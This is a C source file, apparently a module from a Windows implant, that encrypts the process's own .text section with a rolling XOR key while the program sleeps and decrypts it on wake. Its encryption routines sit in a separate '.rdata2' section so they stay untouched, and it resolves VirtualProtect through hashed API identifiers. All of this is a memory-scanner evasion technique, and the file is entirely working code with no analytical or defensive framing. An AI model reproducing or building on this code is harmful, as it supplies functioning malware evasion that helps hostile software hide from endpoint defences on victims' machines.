#include <windows.h>
#include "secenc.h"
#include "resolver.h"

typedef BOOL (WINAPI *tVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);

#define SE_KEY_LEN 16

static BYTE  *s_textBase;
static SIZE_T s_textSize;
static BYTE   s_key[SE_KEY_LEN];
static bool   s_sleeping;
static bool   s_ready;

__attribute__((section(".rdata2")))
static void SeGenKey(void) {
    DWORD t = GetTickCount();
    DWORD p = GetCurrentProcessId();
    for (int i = 0; i < SE_KEY_LEN; i++) {
        t = t * 214013u + 2531011u;
        s_key[i] = (BYTE)((t >> 16) ^ (p >> ((i & 3) * 8)));
    }
}

__attribute__((section(".rdata2")))
static void SeXorSection(void) {
    for (SIZE_T i = 0; i < s_textSize; i++)
        s_textBase[i] ^= s_key[i & (SE_KEY_LEN - 1)];
}

__attribute__((section(".rdata2")))
bool SecEncInit(void) {
    HMODULE hMod = GetModuleHandleA(NULL);
    if (!hMod) return false;

    IMAGE_DOS_HEADER *dos = (IMAGE_DOS_HEADER *)hMod;
    IMAGE_NT_HEADERS *nt  = (IMAGE_NT_HEADERS *)((BYTE *)hMod + dos->e_lfanew);
    IMAGE_SECTION_HEADER *sec = IMAGE_FIRST_SECTION(nt);

    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (sec[i].Name[0] == '.' && sec[i].Name[1] == 't' &&
            sec[i].Name[2] == 'e' && sec[i].Name[3] == 'x' &&
            sec[i].Name[4] == 't') {
            s_textBase = (BYTE *)hMod + sec[i].VirtualAddress;
            s_textSize = sec[i].Misc.VirtualSize;
            s_ready = true;
            return true;
        }
    }
    return false;
}

__attribute__((section(".rdata2")))
void SecEncSleep(void) {
    if (!s_ready || s_sleeping) return;

    tVirtualProtect pVP = (tVirtualProtect)(void *)
        RslrResolve(H_MOD_KERNEL32, H_FN_VIRTUALPROTECT);
    if (!pVP) return;

    SeGenKey();

    DWORD oldProt;
    pVP(s_textBase, s_textSize, PAGE_EXECUTE_READWRITE, &oldProt);
    SeXorSection();
    pVP(s_textBase, s_textSize, oldProt, &oldProt);
    s_sleeping = true;
}

__attribute__((section(".rdata2")))
void SecEncWake(void) {
    if (!s_ready || !s_sleeping) return;

    tVirtualProtect pVP = (tVirtualProtect)(void *)
        RslrResolve(H_MOD_KERNEL32, H_FN_VIRTUALPROTECT);
    if (!pVP) return;

    DWORD oldProt;
    pVP(s_textBase, s_textSize, PAGE_EXECUTE_READWRITE, &oldProt);
    SeXorSection();
    pVP(s_textBase, s_textSize, oldProt, &oldProt);
    SecureZeroMemory(s_key, sizeof(s_key));
    s_sleeping = false;
}

__attribute__((section(".rdata2")))
bool SecEncIsAsleep(void) {
    return s_sleeping;
}
